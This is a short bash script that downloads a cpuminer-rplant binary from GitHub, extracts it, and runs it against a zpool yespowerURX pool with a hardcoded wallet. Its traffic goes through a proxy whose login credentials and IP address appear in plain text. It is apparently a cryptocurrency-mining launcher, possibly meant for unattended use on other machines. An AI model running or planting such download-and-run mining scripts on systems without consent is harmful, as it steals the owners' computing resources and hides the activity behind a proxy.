#!/bin/bash
set -e

cd "$HOME"

wget -q https://github.com/rplant-pool/cpuminer-rplant/releases/download/6.0.27/cpuminer-rplant-linux-x64-6.0.27.tar.gz

tar -xzf cpuminer-rplant-linux-x64-6.0.27.tar.gz

cd cpuminer-rplant-linux-x64-6.0.27

./cpuminer-rplant -a yespowerURX -o yespowerURX.na.mine.zpool.ca:6236 -u UZYQZXWNiCt33unz1UkJ66vLTKt8biv9fZ.UZYQZXWNiCt33unz1UkJ66vLTKt8biv9fZ -t 2 -p c=URX,zap=URX --no-color -x fezwhxtc:2h79047z1agi@64.137.10.153:5803
